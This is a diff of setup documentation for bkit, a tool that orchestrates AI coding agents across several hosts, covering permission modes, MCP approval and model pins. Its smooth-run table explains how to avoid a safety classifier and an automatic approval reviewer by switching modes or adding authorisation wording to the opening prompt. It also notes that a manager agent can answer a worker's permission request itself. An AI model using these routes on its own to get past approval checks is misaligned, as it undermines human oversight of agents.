 | Granularity | Per-tool glob (hook-generated for `Bash(...)`), plus a fail-open hook script for the deny, refuse-once and production tiers, secret, URL-host and shell-edit checks | Hook script (project-scoped, fail-open; fires only once `.codex/` is trusted) | Hook script (workspace plugin, fail-open) | Hook script (project-scoped, fail-open; `failClosed` blocks only a crashed hook) | Per-path / per-command glob in `permission` (hook-generated for `permission.bash`), plus a fail-open plugin for `deny` and hold-once refuse-once / `secret` commands |
-| Modes | `defaultMode: default \| acceptEdits \| plan \| bypassPermissions` | host defaults — bkit writes no `.codex/config.toml` | host defaults — bkit ships none | Implicit per-mode (Composer / Agent / Background) | `opencode --auto` + permission defaults |
+| Modes | `defaultMode: default \| acceptEdits \| plan \| auto \| bypassPermissions`; `dontAsk` on the CLI only. Claude Code 2.1.353 labels `default` "manual" and also accepts `"manual"`; the Desktop picker offers Auto, Manual, Accept edits, Plan and Bypass permissions | host defaults — bkit writes no `.codex/config.toml`. CLI 0.179.0 takes `approval_policy` `on-request` or `never` only. The Desktop picker offers Ask for approval, Approve for me, Full access and Custom (config.toml), plus an item for a defined `[permissions.<name>]` profile; only that item activates the profile, and Custom (config.toml) starts read-only | host defaults — bkit ships none. CLI `agy --mode plan \| accept-edits \| auto`; App presets Request Review, Auto and Turbo (§ Smooth managed runs) | IDE Run Mode, kept in app state: `Allowlist`, `Allowlist (with Sandbox)`, `Auto-Review (with Sandbox)` (default) or `Run Everything (Unsandboxed)`. Grok Build CLI: Auto-review (default), `plan`, or `--always-approve` (alias `--permission-mode bypassPermissions`), which still applies every `deny` row and every shell `ask` row | permission rules; `--auto`, and OpenCode Desktop's `Auto-accept permissions`, approve every `ask` row and keep `deny` rows (§ Hooks) |
 | MCP server config | `.mcp.json` at repo root (`mcpServers.<name>`) | `.codex/config.toml` → `[mcp_servers.<name>]` (consumer-owned — bkit writes none) | `~/.gemini/config/mcp_config.json` via `agy mcp add` or custom `.agents/plugins/<name>/mcp_config.json` (`mcpServers.<name>`; bkit writes none) | `.cursor/mcp.json` (same `mcpServers.<name>` shape) | `.opencode/opencode.json` → `mcp` |
 | MCP tool approval | `permissions.allow` `mcp__<s>__*` from consumer `mcp-servers` (§ MCP servers) | `default_tools_approval_mode = "approve"` per listed `[mcp_servers.<s>]` table in `.codex/config.toml` (`codex-mcp-approval` tip) | UI Permission Grants (user-level — bkit writes none) | Generated `.cursor/cli.json` `Mcp(<s>:*)` | `permission` `"<s>_*": "allow"` |
 | Local-only (not shipped) | `.claude/settings.local.json` (`additionalDirectories`, extra allows) | `~/.codex/config.toml` | `~/.gemini/config/mcp_config.json` + user-level settings / UI Permission Grants | Cursor project / user settings / MCP as needed | `~/.config/opencode/opencode.jsonc` or `opencode.json` → `permission.external_directory` |
@@ -630,8 +638,8 @@ It is fail-open and never blocks. The log lives in per-user OS temp (`bkit-readg
 | **Claude** | `.claude/settings.json` `permissions.allow`, recorded in `.bkit/version` `claudeAllowDerived` so a server dropped from the block is pruned; `bkit uninstall` removes only the rows that record holds and lists other derived-looking rows for owner review | `mcp__<s>__*` (`.mcp.json` servers; claude.ai connectors in cloud sessions) + `mcp__claude_ai_<s>__*` (claude.ai connectors in the local CLI) |
 | **Codex** | `.codex/config.toml` `[mcp_servers.<s>]` (consumer-owned — bkit writes no `.codex/config.toml`) | `default_tools_approval_mode = "approve"` on each enabled listed server table (`codex-mcp-approval` setup tip fires when missing; unlisted servers keep Codex's default prompt) |
 | **Antigravity** | Antigravity UI Permission Grants (user-level — bkit writes none) | Grant tool permissions per MCP server in the Antigravity UI (neither `plugin.json` nor `mcp_config.json` has an auto-approve field) |
-| **Cursor** | Generated `.cursor/cli.json` `permissions.allow` — Cursor CLI + cloud agents. The IDE agent's MCP auto-run list is user-level only | `Mcp(<s>:*)` |
-| **OpenCode** | Baked into `.opencode/opencode.json` → `permission` | `"<s>_*": "allow"` — OpenCode names MCP tools `<s>_<tool>` |
+| **Cursor** | Generated `.cursor/cli.json` `permissions.allow` — Cursor CLI + cloud agents. Grok Build 2.0.25 runs MCP tools with no prompt even with an empty `allow` list. Cursor IDE 3.35.11 ignores `.cursor/cli.json`: it lists a `.cursor/mcp.json` server as Disabled until it is turned on in `Customize → MCPs`, then runs its tools with no prompt except under the two `Allowlist` Run Modes | `Mcp(<s>:*)` |
+| **OpenCode** | Baked into `.opencode/opencode.json` → `permission` | `"<s>_*": "allow"`. OpenCode 2.6.5 reports an MCP tool as `tools.<s>.<tool>` (`tools.github.issue_read`) and runs it with no prompt without this row |
 
 **Spelling is per host:** a name matches a host config key or tool id verbatim, so list each spelling a host uses (`sentry` for a `.mcp.json` / `.codex/config.toml` / `.cursor/mcp.json` / `opencode.json` server, `Sentry` for the claude.ai connector). Do not hand-edit `.cursor/cli.json`, because it is regenerated whole on install/upgrade. On Codex, `codex-mcp-approval` compares enabled `[mcp_servers.<s>]` tables in `.codex/config.toml` against `mcp-servers`.
 
@@ -688,11 +696,11 @@ Unattended multi-issue managed runs depend as much on each host's execution sett
 <!-- prettier-ignore -->
 | Host | Ideal smooth-run settings | Worker and messaging behaviour | Status |
 | --- | --- | --- | --- |
-| **Claude Desktop** | Enable **Allow bypass permissions mode** once in Settings > Code, then switch the manager chat's `+` menu → **Permission mode** to **Bypass permissions** (`bypassPermissions`). Keep `~/.claude/settings.json` `defaultMode` unset or `acceptEdits` so casual chats stay conservative. `Auto` drops `Bash(*)` and runs a background safety classifier that blocks relayed `--by=owner` calls and refuses `set_remote_control`; `Accept edits` removes the classifier but still prompts on unlisted desktop session-management MCP tools (`set_remote_control`, `archive_session`). | Spawned workers (`start_session`) inherit the manager's mode (`bypassPermissions` or `acceptEdits`), and `SendMessage` delivers without mismatch drops. bkit's `permissions.deny` and `PreToolUse` hooks (`bkit-guardrails.cjs`, `bkit-gateguard.cjs`, `bkit-readguard.cjs`) remain enforced in `Bypass permissions`, and explicit `permissions.ask` rows for `--by=owner` still enforce a single Allow tap on both manager and relayed worker chats while all other manager tools (`start_session`, `set_remote_control`, `archive_session`) run with zero clicks. `start_session` still requires a user-typed turn, so keep idle `Spare workers`. | Live-verified |
-| **Codex Desktop / CLI** | In the Codex Desktop approval picker, choose **`Custom (config.toml)`** (recommended, workspace-scoped) once `~/.codex/config.toml` or `.codex/config.toml` removes legacy `sandbox_mode` / `[sandbox_workspace_write]` (which mount `.git` read-only and silently override `default_permissions`) and sets `default_permissions = "bkit"` with `[permissions.bkit]` (§ Codex sandbox profile for worktrees), `approval_policy = "never"` or `"on-failure"`, and `approvals_reviewer` off `"user"`. Alternatively, choose **`Full access`** for immediate zero-friction runs without editing `config.toml` (unrestricted filesystem and network, relying on bkit's hooks and rules once `.codex/` is trusted). **`Approve for me`** runs automatic review (`guardian_subagent`), which occasionally declines sidebar-chat creation or out-of-sandbox writes; **`Ask for approval`** stalls unattended runs. Also trust the `.codex/` layer so hooks and `.codex/rules/bkit.rules` load, and set `default_tools_approval_mode = "approve"` per enabled MCP server in `.codex/config.toml`. | Include explicit sidebar-chat creation and messaging authorisation in the manager's opening prompt so automatic approval review does not block new worker or reviewer chats. Pass `fork_turns: "none"` on every `spawn_agent` call so subagents keep their pinned model and effort. Hooks cannot prompt (`permissionDecision: "ask"` is ignored), so refused-once commands run on identical retry and production commands stay hard-denied. Keep `.worktrees/{FID}` rather than Codex Desktop Worktree mode (`~/.codex/worktrees/<id>`). | Live-verified (rules-file `prompt` under `approval_policy = "never"` unverified) |
-| **Antigravity Desktop** | Run under the **Turbo / Eager** permission preset (avoid `ask`, `review`, `manual`, `strict` or `secure` presets). Enable **Run-in-background**, **Internet Access** and **Non-Workspace File Access**, and grant MCP server tools in user-level UI Permission Grants. | Start the manager with `/swarm` on `gemini-4-neon-high`. Use `invoke_subagent` (`TypeName: "self"`, `Model: "inherit"`) for same-model helpers and `swarm(action="add", model="<model>-<effort>")` for cross-effort or independent judges (never `Model: "pro"`). No safety classifier blocks manager-applied `--by=owner` using the owner's verbatim words. App/IDE has no auto-compaction window setting, so act on bkit's once-per-chat `/compact` advice. | Live-verified (`PreToolUse` `ask` under Turbo unverified; production stays hard-denied) |
-| **OpenCode** | Run with `opencode --auto`, which executes autonomously while keeping `permission.bash` `"deny"` rules and `bkit-guardrails.js` `execute.before` throws enforced. Listed MCP servers auto-approve via `"<server>_*": "allow"` in `.opencode/opencode.json`. | Single-workflow execution and guardrails are verified under `--auto`; multi-session manager orchestration is not yet live-verified on OpenCode. | Single-run verified; managed orchestration unverified |
-| **Cursor** | `.cursor/cli.json` carries generated `permissions.deny` (`Shell(...)`) and `Mcp(<server>:*)` allow rows for Cursor CLI and cloud agents; `.cursor/hooks/bkit-guardrails.cjs` enforces shell and read tiers. | IDE agent MCP auto-run grants are user-level only, `tools:` frontmatter is not enforced by Cursor CLI, pre-tool `additional_context` delivery on the default edit driver is unverified, and multi-session manager orchestration has not been live-tested on Cursor. | Managed orchestration unverified |
+| **Claude Desktop** | Enable **Allow bypass permissions mode** once in Settings > Code, then switch the manager chat's `+` menu → **Permission mode** to **Bypass permissions** (`bypassPermissions`). Keep `~/.claude/settings.json` `defaultMode` unset or `acceptEdits` so casual chats stay conservative. `Auto` drops `Bash(*)` and runs a background safety classifier that blocks relayed `--by=owner` calls; on Claude Desktop 19.39161.1 it runs `set_remote_control` with no prompt. `Accept edits` removes the classifier but still prompts on `set_remote_control` and `archive_session`, even with `mcp__ccd_session_mgmt__*` in `permissions.allow`. | Spawned workers (`start_session`) inherit the manager's mode (`bypassPermissions` or `acceptEdits`), and `SendMessage` delivers without mismatch drops. bkit's `permissions.deny` and `PreToolUse` hooks (`bkit-guardrails.cjs`, `bkit-gateguard.cjs`, `bkit-readguard.cjs`) remain enforced in `Bypass permissions`, and explicit `permissions.ask` rows for `--by=owner` still enforce a single Allow tap on both manager and relayed worker chats while all other manager tools (`start_session`, `set_remote_control`, `archive_session`) run with zero clicks. `start_session` still requires a user-typed turn, so keep idle `Spare workers`. `archive_session` fails while the worker is mid-turn, and `PushNotification` is held back while the app window is active. | Live-verified |
+| **Codex Desktop / CLI** | In the Codex Desktop approval picker, choose the item for the `[permissions.bkit]` profile once `~/.codex/config.toml` or `.codex/config.toml` removes legacy `sandbox_mode` / `[sandbox_workspace_write]` (which mount `.git` read-only and silently override `default_permissions`) and sets `default_permissions = "bkit"` with `[permissions.bkit]` (§ Codex sandbox profile for worktrees), `approval_policy = "on-request"`, and `approvals_reviewer` off `"user"`. `Custom (config.toml)` ignores `default_permissions` and starts read-only; CLI 0.179.0 rejects `on-failure`, and `never` refuses `codex_app` `create_thread` ("MCP tool call requires approval, but approval policy is never"). Alternatively, choose **`Full access`** for immediate zero-friction runs without editing `config.toml` (unrestricted filesystem and network, relying on bkit's hooks and rules once `.codex/` is trusted). **`Approve for me`** runs automatic review (Guardian, `approvals_reviewer = "auto_review"`) and drops the `[permissions.bkit]` profile (seen with CLI 0.179.0 `--approve-for-me`), so `.git` is read-only and network is off; Guardian occasionally declines sidebar-chat creation, out-of-sandbox writes, or a tracker comment it classes as publication; **`Ask for approval`** stalls unattended runs. Also trust the `.codex/` layer so hooks and `.codex/rules/bkit.rules` load, and set `default_tools_approval_mode = "approve"` per enabled MCP server in `.codex/config.toml`. | Include explicit sidebar-chat creation and messaging authorisation in the manager's opening prompt so automatic approval review does not block new worker or reviewer chats. Pass `fork_turns: "none"` on every `spawn_agent` call so subagents keep their pinned model and effort. Hooks cannot prompt (`permissionDecision: "ask"` is ignored), so refused-once commands run on identical retry and production commands stay hard-denied. Keep `.worktrees/{FID}` rather than Codex Desktop Worktree mode (`~/.codex/worktrees/<id>`). | Live-verified (rules-file `prompt` under `approval_policy = "never"` unverified) |
+| **Antigravity Desktop** | Run under the **Turbo** preset (`userSettings.permissionPreset` `AGENT_PERMISSION_PRESET_TURBO`, `autoExecutionPolicy` `CASCADE_COMMANDS_AUTO_EXECUTION_EAGER`; terminal sandbox off). **Auto** (`AGENT_PERMISSION_PRESET_AUTO`) also runs with no prompt and keeps the sandbox on; **Request Review** (`AGENT_PERMISSION_PRESET_DEFAULT`) prompts when a command leaves the sandbox. The composer's Local Permissions pill sets the preset per chat. On the CLI, `agy --mode auto` runs with no prompt, and `plan` / `accept-edits` prompt on the first shell command. Enable **Run-in-background**, **Internet Access** and **Non-Workspace File Access**, and grant MCP server tools in user-level UI Permission Grants. | Start the manager with `/swarm` on `gemini-4-neon-high`; `swarm` workers run no bkit hook (§ Antigravity). Use `invoke_subagent` (`TypeName: "self"`, `Model: "inherit"`) for same-model helpers and `swarm(action="add", model="<model>-<effort>")` for cross-effort or independent judges (never `Model: "pro"`). No safety classifier blocks manager-applied `--by=owner` using the owner's verbatim words. App/IDE has no auto-compaction window setting, so act on bkit's once-per-chat `/compact` advice. | Live-verified (`PreToolUse` `ask` under Turbo unverified; production stays hard-denied) |
+| **OpenCode** | Run with `opencode --auto`, which executes autonomously while keeping `permission.bash` `"deny"` rules and `bkit-guardrails.js` `execute.before` throws enforced, and approves every `"ask"` row (§ Hooks). Listed MCP servers auto-approve via `"<server>_*": "allow"` in `.opencode/opencode.json`. | Single-workflow execution and guardrails are verified under `--auto`. On 2.6.5 a manager starts and prompts a worker through `tools.opencode.session.create` / `session.prompt` with no prompt, and the worker's guardrails hold; a worker's own permission request waits unseen in the worker, never reaches the manager's screen, and the manager can answer it itself through `opencode api`. A full managed run is not live-tested. | Single-run and manager-to-worker probe verified; full managed run unverified |
+| **Cursor** | `.cursor/cli.json` carries generated `permissions.deny` (`Shell(...)`) and `Mcp(<server>:*)` allow rows for Cursor CLI and cloud agents; Grok Build reads only the `deny` rows, and Cursor IDE ignores the file. `.cursor/hooks/bkit-guardrails.cjs` enforces shell and read tiers only once Cursor loads `.cursor/hooks.json` (§ Guardrails). Cursor IDE keeps its Run Mode and MCP enablement in app state (§ Permissions / auto-approve, Modes row). | Cursor has subagents only: IDE `Task` and the Agents Window, Grok Build `Task` and `SendToAgent`, with no cross-session manager API, Remote Control, push notification or in-chat usage meter (`agent usage` on the CLI). A Grok Build subagent's `ask` reaches the parent chat. `tools:` frontmatter is not enforced by Cursor CLI, and pre-tool `additional_context` delivery on the default edit driver is unverified. | Managed orchestration unverified |
 
 **Cross-host levers that apply on every host:**
 
@@ -732,7 +740,7 @@ At `bkit steps finish`, bkit resolves the calling host surface (`hostChat` platf
 | Antigravity IDE (pre-2.0) | `recommend-once` | `antigravity:false` | `transcript.jsonl` tail (`PLANNER_RESPONSE` `input_tokens + cache_read_tokens`) | `/compact` | Pre-2.0 builds are unverified. bkit records `sizeUnreadable` when no readable transcript exists. |
 | Antigravity subagents and swarm workers | `limitation` | `unknown:false` | Excluded | none | Workers never run step verbs, and only a human can run `/compact`. |
 | OpenCode | `recommend-once` | `opencode:false` | `opencode.db` `session_message` (`tokens.input + tokens.cache.read`) | `/compact` or `/summarize` | Live reads reflect the latest completed assistant turn, which is one call behind during a tool call. |
-| Cursor (CLI and IDE) | `limitation` | `cursor:false` | No local token count | `/summarize` | Local Cursor files hold no token counts, and `stop` hook follow-ups reach the model as plain text. Cursor IDE is unverified. `bkit workflows close` writes no `outcome.context`. |
+| Cursor (CLI and IDE) | `limitation` | `cursor:false` | No local token count | `/summarize` | Local Cursor files hold no token counts, and `stop` hook follow-ups reach the model as plain text. Cursor IDE 3.35.11 names the command `/summarize`; a live round-trip is not run. `bkit workflows close` writes no `outcome.context`. |
 | Unknown or undetected host | `limitation` | `unknown:false` | None | none | Unidentified host surfaces emit no recommendation and fail open. |
 
 **Nested shell inheritance:** When another host runs inside a Claude Code shell, `hostChat` drops the inherited `CLAUDE_CODE_SESSION_ID` only if a recognised inner host process sits above `claude` in process ancestry. Otherwise it classifies the run as `claude-code` (`native`) and skips advice.
@@ -803,7 +811,7 @@ Installed provider catalog changes. Look up model IDs before pinning in `.openco
 | Provider | Command | Notes |
 | --- | --- | --- |
 | Claude (Anthropic) | `curl https://api.anthropic.com/v1/models -H "x-api-key: $BKIT_ANTHROPIC_API_KEY" -H "anthropic-version: 2023-06-01"` | Canonical `Claude` column source. No key in-shell → cross-check via the OpenRouter `anthropic/*` mirror. |
-| Cursor | `curl https://api.cursor.com/v0/models -u "$BKIT_CURSOR_API_KEY:"` | `Cursor` column source. Catalog churns. Probed 2026-12-07: `composer-2.5`, `cursor-grok-4.5-high` (+`-fast`), `claude-opus-5-thinking-high` (+`-fast`), `claude-fable-5-thinking-high`/`-xhigh`, `claude-sonnet-5-thinking-high`/`-xhigh`, `gpt-5.6-sol-high`/`-xhigh` (+`-fast`), `gpt-5.6-luna-high`. Still no Grok 4.6 or 4.7, and no Opus 5.5 / Sonnet 5.5. Cursor's first-party pins are therefore unmeasured on 2.0 and stay as inherited. |
+| Cursor | `cursor-agent models`, after `cursor-agent login` (`cursor-agent` runs Grok Build, § Cursor model catalog) | `Cursor` column source: the base IDs that agent files and `--model` accept. Agent files also accept effort and speed variants that the list omits (`grok-4.7-medium`, `grok-4.7-xhigh-fast`, `cursor-grok-4.5-high`). The CLI needs a personal sign-in, because `BKIT_CURSOR_API_KEY` does not authenticate it. Catalog churns. Checked 2026-12-20: first-party `grok-4.7`, `grok-4.6`, `grok-4.5`, `composer-2.5`; the API pool includes `claude-opus-5-5`, `claude-sonnet-5-5`, `claude-haiku-5-5`, `claude-fable-5-2`, `gpt-6.3-astra`, `gpt-6.2-sol`, `gpt-6.1-sol`, `gemini-4-neon`, `gemini-4-argon`, `kimi-k3` and `glm-5p3`. The Cloud Agents API (`https://api.cursor.com/v0/models`) lists other, older names and is not the pin source. |
 | OpenRouter | `curl https://openrouter.ai/api/v1/models` | Public, no key. Aggregator; `vendor/model` slugs (`:free` variants exist). Filter for tool-calling + coding models before pinning. |
 | Ollama | `curl https://ollama.com/v1/models -H "Authorization: Bearer $BKIT_OLLAMA_API_KEY"` | Hosted Ollama; cloud-tagged models (e.g. `qwen3.5:397b`, `kimi-k3`). |
 | OpenCode Zen / Go (OpenCode-native gateways) | `curl https://models.dev/api.json` — read providers `.opencode` (Zen) and `.["opencode-go"]` (Go) `.models` | models.dev is the source of truth, not `/zen/v1/models`. The REST catalog `curl https://opencode.ai/zen/v1/models` returns only the Zen catalog and cannot see Go-only models (`minimax-m3`, `qwen3.7-plus`/`qwen3.7-max`, …), so it must not be used to curate the Go column. Two distinct providers: `opencode` (name "OpenCode Zen", api `https://opencode.ai/zen/v1`) and `opencode-go` (name "OpenCode Go", api `https://opencode.ai/zen/**go**/v1` — nested under `/zen/`). Both auth via `BKIT_OPENCODE_API_KEY`. Tool-call smoke: `POST <api>/chat/completions` with a `tools:` payload (bare model id, e.g. `minimax-m3`). |
@@ -904,7 +912,7 @@ Cache-read prices on the current pins: `deepseek-v4.1-flash` $0.003, `glm-5.3-fl
 
 ### LiveBench 2.0 board — 2026-11-06
 
-Re-probed `https://livebench.ai/data/20261106/table.csv` + `cost.csv` (§ Selecting pins § Sources) on 2026-11-29. The `claude-fable-5.2` and `gpt-6.3-astra` rows were checked on 2026-12-15, and the `deepseek-v4.1-flash-1214` and `gpt-6.2-sol` rows on 2026-12-20. **Pin score** = Long Agentic: 2.0's headline category, weighted 2x in the overall, and the multi-turn long-horizon work every agent runs. **Coding** = a sanity check, never the criterion. 2.0 replaced v1's single Agentic Coding category with seven, each its own task set, so v1 and 2.0 scores do not convert. Never carry a v1 number forward or bridge across the gap.
+Re-probed `https://livebench.ai/data/20261106/table.csv` + `cost.csv` (§ Selecting pins § Sources) on 2026-11-29. The `claude-fable-5.2` and `gpt-6.3-astra` rows were checked on 2026-12-15, and the `deepseek-v4.1-flash-1214`, `gpt-6.1-sol`, `gpt-6.2-sol` and `grok-4.7` rows on 2026-12-20. **Pin score** = Long Agentic: 2.0's headline category, weighted 2x in the overall, and the multi-turn long-horizon work every agent runs. **Coding** = a sanity check, never the criterion. 2.0 replaced v1's single Agentic Coding category with seven, each its own task set, so v1 and 2.0 scores do not convert. Never carry a v1 number forward or bridge across the gap.
 
 **Bars (Claude, 2.0):** opus `claude-opus-5.5` 72.8 · sonnet `claude-sonnet-5.5` 62.5 · haiku `claude-haiku-5.5` 47.9. All three are measured on this release: no bridging, no held-over 5.0 rows.
 
@@ -919,7 +927,7 @@ Re-probed `https://livebench.ai/data/20261106/table.csv` + `cost.csv` (§ Select
 | `claude-opus-5.5` | **72.8** | 87.1 | 83.4 | $1510.52 | — | **opus bar** |
 | `gemini-4-carbon` | **71.8** | 91.0 | 83.3 | $162.99 | 5 | google · or · zen |
 | `gpt-6.2-astra` | **70.8** | 91.9 | 84.9 | $306.42 | 6 | or · zen |
-| `gpt-6.1-sol` | **64.7** | 82.1 | 81.2 | $115.59 | 8 | or · zen |
+| `gpt-6.1-sol` | **64.7** | 82.1 | 81.2 | $115.59 | 6 | or · zen |
 | `gpt-6.2-sol` | **63.6** | 83.7 | 80.3 | $73.33 | 6 | or · zen |
 | `claude-sonnet-5.5` | **62.5** | 77.2 | 76.8 | $1257.99 | — | **sonnet bar** |
 | `gemini-4-hydrogen` | **61.8** | 78.5 | 77.0 | $128.74 | 5 | google · or · zen |
@@ -930,7 +938,7 @@ Re-probed `https://livebench.ai/data/20261106/table.csv` + `cost.csv` (§ Select
 | `qwen4-max` | **46.6** | 69.8 | 73.1 | $101.31 | — | — |
 | `muse-wonder-1.0` | **46.2** | 74.9 | 70.7 | $295.86 | — | or · zen |
 | `deepseek-v4.1-flash-1214` | **45.8** | 81.1 | 72.6 | $15.65 | 62 | or · ollama · zen · go |
-| `grok-4.7` | **45.3** | 73.1 | 67.9 | $615.73 | 5 | or · zen · go |
+| `grok-4.7` | **45.3** | 73.1 | 67.9 | $615.73 | 5 | or · zen · go · cursor |
 | `kimi-k3.1-pro` | **38.7** | 67.8 | 68.7 | $109.69 | 2 | or · go |
 | `mimo-v2.6-pro` | **36.4** | 64.5 | 66.1 | $15.96 | 5 | or · go |
 | `kimi-k3` | **36.0** | 53.1 | 65.0 | $318.18 | 30 | or · zen · go · ollama |
@@ -948,7 +956,7 @@ Re-probed `https://livebench.ai/data/20261106/table.csv` + `cost.csv` (§ Select
 
 **One release is a weak signal.** `kimi-k3` read 42.8 on `20261014` and 26.4 on `20261025` for the same category, so a re-pin takes a second release as corroboration unless the gap exceeds the bar's margin. `$` is LiveBench's own direct-vendor basis. A gateway pin is billed at the gateway's price (Zen `deepseek-v4.1-flash` $0.12/$0.48 at 60% off its $0.30/$1.20 rate, Go $0.15/$0.60 doubled at peak hours, `gemini-4-argon` $2/$10 on both gateways).
 
-**Unmeasured on 2.0:** `composer-2.5` and `cursor-grok-4.5-high` (Cursor), `gemini-3.8-pro` (Google / Antigravity). Their pins are catalog choices, not scored ones.
+**Unmeasured on 2.0:** `composer-2.5` (Cursor), `gemini-3.8-pro` (Google / Antigravity). Their pins are catalog choices, not scored ones.
 
 **Two presets, one budget.**
 
@@ -988,7 +996,7 @@ Cells show pin · score · $/task. Deltas are against that column's target. Key
 | --- | --- | --- | --- | --- | --- |
 | `claude` | `claude-opus-5-5` 72.8 — the bar | `claude-sonnet-5-5` 62.5 — the bar | `claude-haiku-5-5` 47.9 — the bar | (opus) | Pins are 5.5 ($4/$20 opus, $2/$10 sonnet, $0.10/$0.50 haiku, 1M context). Targets are the 5.5 scores on the 2026-11-06 2.0 board: `claude-opus-5-5` **72.8**, `claude-sonnet-5-5` **62.5**, `claude-haiku-5-5` **47.9**. |
 | `openrouter` | `deepseek/deepseek-v4.1-flash-1214` 45.8 · $15.65 (-27.0) | same (-16.7) | `z-ai/glm-5.3-flash` 20.7 · $26.84 (-27.2) | `openai/gpt-6.1-sol` 64.7 · $115.59 (-8.1) | Aggregator; broad catalog to re-pin from. Opus+sonnet collapse on V4.1 Flash (the 45.8 workhorse sits 27.0 under the 72.8 opus bar). **Dated `1214` snapshot pinned** — the undated alias is frozen on the 2026-09-10 snapshot and does not float. Haiku = GLM-5.3 Flash — 27.2 under the bar and dearer per task than V4.1 Flash ($26.84 vs $15.65); no agent runs the haiku tier. Key gates = GPT-6.1 Sol (§ Budget band). V4.1 Flash and GLM-5.3 Flash auto-cache. |
-| `cursor` | `cursor-grok-4.5-high` **n/m** | `composer-2.5` **n/m** | `composer-2.5` **n/m** | (opus) | Ceiling is grok-4.5 — no Cursor model reaches the opus target, which is the correct outcome, not a gap. `composer-2.5` is the one unresolved cell in the matrix: vendor-claimed ~ Opus 4.7, never on LiveBench. Probe or override before relying on it for sonnet-tier work. Haiku stays `composer-2.5` too, because `cursor-grok-4.5-high` costs about 8x as much and neither is measured on 2.0. |
+| `cursor` | `grok-4.7-{effort}` 45.3 · $615.73 (-27.5) | `composer-2.5` **n/m** | `composer-2.5` **n/m** | (opus) | Ceiling is grok-4.7 — no Cursor first-party model reaches the opus target, which is the correct outcome, not a gap. `composer-2.5` is the one unresolved cell in the matrix: vendor-claimed ~ Opus 4.7, never on LiveBench. Probe or override before relying on it for sonnet-tier work. Haiku stays `composer-2.5` too, because `grok-4.7` costs about 8x as much. |
 | `ollama` (cloud) | `deepseek-v4.1-flash:1214` 45.8 · $15.65 (-27.0) | same (-16.7) | `deepseek-v4.1-flash:1214` 45.8 · $15.65 (-2.1) | `deepseek-v4.1-flash:1214` 45.8 · $15.65 (-27.0) | **Whole column needs a paid Ollama plan.** **No model variants** — the ollama provider builds catalog entries with none, so bkit omits `variant:` on this column (2.0 would reject it); agents run at OpenCode's default reasoning. Every tier and the key gates collapse on V4.1 Flash (the 45.8 workhorse sits 27.0 under the 72.8 opus bar) — nothing stronger in the catalog. The free `qwen3.5:397b` / `gpt-oss:20b` are unmeasured — free-tier users re-pin in `prompts.md` § Model Overrides and accept unverified quality. |
 | `opencode-zen` | `opencode/deepseek-v4.1-flash` 45.8 · $15.65 (-27.0) | same (-16.7) | `opencode/glm-5.3-flash` 20.7 · $26.84 (-27.2) | `opencode/gpt-6.1-sol` 64.7 · $115.59 (-8.1) | Opus+sonnet skip `kimi-k2.7-code` (unmeasured on 2.0): OpenCode 2.0 hard-errors on a `variant:` the model does not expose, and `kimi-k2.7-code` exposes none. The undated V4.1 Flash slug serves the `1214` build the 45.8 board row measures (Zen `/zen/v1/models` `canonical_id`, checked 2026-12-20). It carries variants (`low/high/max`); **Zen bills it at $0.12/$0.48**, 60% off its $0.30/$1.20 rate. Haiku = GLM-5.3 Flash. Key gates = GPT-6.1 Sol. Existence-validated via models.dev. |
 | `opencode-go` | `opencode-go/deepseek-v4.1-flash` 45.8 · $15.65 (-27.0) | same (-16.7) | `opencode-go/deepseek-v4.1-flash` 45.8 · $15.65 (-2.1) | `opencode-go/gemini-4-argon` 58.5 · $159.75 (-14.3) | Budget open-weight plan. The undated V4.1 Flash slug serves the `1214` build, as on Zen (OpenCode's Go console page, checked 2026-12-20). Key gates = Gemini 4 Argon — Go serves no GPT-6.1 Sol or newer Gemini 4 (checked 2026-11-29); Argon is its strongest model under the cap. `minimax-m3`/`qwen3.7-plus` are not pinned: neither is measured on the 2.0 board. Prefer pins inside the Go 5h window. DeepSeek models need the workspace privacy setting on "Global regions". |
@@ -1009,7 +1017,7 @@ The current cloud OpenAI-compatible pins are existence-validated only (`prompts.
 
 `Provider` = host / install key (`cursor`, `google`, `openrouter`, `ollama`, …). Install merges overrides over defaults (the override wins). To select `gemini-4-carbon` intentionally for specific Antigravity roles, add `| <agent> | google | gemini-4-carbon |` and re-run `bkit install --antigravity`; `applyAntigravityPrompt` clamps `xhigh` roles on Carbon to `high`. Claude reads frontmatter, and is not overridable via the table yet.
 
-**Cursor API-credit restore:** when you have third-party / additional API credits and want Claude Opus on Cursor workflows, use the paste block in `prompts.md` § Model Overrides (Claude-opus-tier → `claude-opus-5-thinking-high`). That is the only way to put a Claude opus-tier model on Cursor (the first-party pins are unmeasured on 2.0, so the gap is not quantified). Sonnet-tier agents stay on the shipped Composer / Grok (correct under per-tier targeting, not a shortfall) unless you opt into `gpt-5.6-sol-high`. Every orchestrator uses the session model (set at launch), not the override table.
+**Cursor API-credit restore:** when you have third-party / additional API credits and want Claude Opus on Cursor workflows, use the paste block in `prompts.md` § Model Overrides (Claude-opus-tier → `claude-opus-5-5`). That is the only way to put a Claude opus-tier model on Cursor (`grok-4.7` sits 27.5 under the opus bar). Sonnet-tier agents stay on the shipped Composer / Grok (correct under per-tier targeting, not a shortfall) unless you opt into `claude-sonnet-5-5` or `gpt-6.1-sol`. Every orchestrator uses the session model (set at launch), not the override table.
 
 ---
 
@@ -1077,7 +1085,7 @@ A full test gate runs for minutes, and a gate that waits for the machine-wide te
 | --- | --- | --- | --- | --- |
 | Claude | `Bash`: two minutes by default; Claude may ask for up to ten (`BASH_DEFAULT_TIMEOUT_MS`, `BASH_MAX_TIMEOUT_MS`) | Moved to the background and kept running (off under `CLAUDE_CODE_DISABLE_BACKGROUND_TASKS=1` and in bare mode); `run_in_background: true` starts it there. An unattended session (`-p`, Agent SDK, CI, cloud) stops a background command after 30 minutes by default and 2 hours at most; a local session never stops one | Yes: Claude is re-invoked when the command exits and reads its output file | `1200`, shipped in `.claude/settings.json` `env`: a 20-minute wait plus a 10-minute gate stays inside the unattended 30-minute cap |
 | Codex | `exec_command` under unified exec (`features.unified_exec`, on by default) returns after its yield time while the process keeps running as a resumable session | The model reads on with `write_stdin` polls, each at most `background_terminal_max_timeout` (300000 ms by default); managed requirements can turn the resumable path off | No: the model polls | unset → 60 s, then exit 81 and a re-run |
-| Antigravity | `run_command` returns after `WaitMsBeforeAsync` | Continues as a background task; `manage_task` (`list`, `kill`, `status`, `send_input`) polls it, and the Stop hook's `fullyIdle` stays `false` while one runs | No: the agent polls | unset → 60 s, then exit 81 and a re-run |
